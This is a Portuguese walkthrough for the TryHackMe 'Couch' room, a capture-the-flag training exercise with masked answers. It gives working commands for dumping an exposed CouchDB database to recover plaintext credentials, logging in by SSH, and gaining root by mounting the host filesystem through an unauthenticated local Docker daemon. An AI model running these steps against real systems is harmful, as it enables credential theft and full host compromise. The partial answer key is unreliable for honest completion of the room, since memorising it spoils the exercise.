# Couch

- Sala: [TryHackMe — Couch](https://tryhackme.com/room/couch)
- Categoria: exploração web e sistemas
- Técnicas: banco documental exposto, credenciais em JSON, SSH e API Docker local.

## Enumeração

Inicie somente a Lab Machine e use a Kali local conectada à VPN. Varra todas as portas TCP, pois a porta do banco pode ficar fora do conjunto padrão do Nmap:

```sh
nmap -sV -p- <IP>
curl -s http://<IP>:5984/
curl -s 'http://<IP>:5984/<ROTA_DE_LISTAGEM>'
```

A resposta da raiz da API identifica o produto e a versão. Consulte a documentação dessa versão e enumere os endpoints de administração e listagem de bancos; seus caminhos são perguntas da sala. Depois, inspecione o banco de dados com nome sugestivo e inclua os documentos na resposta:

```sh
curl -s 'http://<IP>:5984/secret/_all_docs?include_docs=true'
```

O documento contém uma propriedade `passwordbackup` no formato `usuário:senha`. Use essas credenciais apenas na máquina da sala.

## Acesso e escalada

Entre por SSH com a conta encontrada e leia `~/user.txt`. A enumeração local e o histórico de comandos mostram Docker com daemon TCP em `127.0.0.1:2375`. Esse endpoint local responde sem autenticação. Confira a versão e as imagens disponíveis:

```sh
curl -s http://127.0.0.1:2375/version
docker -H 127.0.0.1:2375 images
```

Se a imagem `alpine` estiver presente, monte a raiz do host somente para leitura em um contêiner temporário e leia a prova de root:

```sh
docker -H 127.0.0.1:2375 run --rm -v /:/mnt:ro alpine cat /mnt/root/root.txt
```

O daemon Docker executa com privilégios de root e faz a montagem do sistema do host, apesar de o usuário SSH não pertencer ao grupo `docker`. `--rm` remove o contêiner após a leitura. Confirme as respostas na sala e encerre a Lab Machine.

## Referência

- [Relato sobre o banco e Docker na sala Couch](https://doce.sh/blog/tryhackme-couch)

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| - | 1 | Quantas portas abertas? | `...` |
| - | 2 | Sistema de banco de dados? | `Cou...` |
| - | 3 | Porta do banco de dados? | `59...` |
| - | 4 | Versão do banco de dados? | `1.6...` |
| - | 5 | Caminho da ferramenta web de administração? | `_ut...` |
| - | 6 | Caminho para listar os bancos? | `_al...` |
| - | 7 | Credenciais encontradas? | `ate...` |
| - | 8 | user.txt | `THM{1ns...}` |
| - | 9 | root.txt | `THM{RCE...}` |

## Arquivos auxiliares

Este guia não requer arquivos auxiliares; os comandos estão no próprio texto.
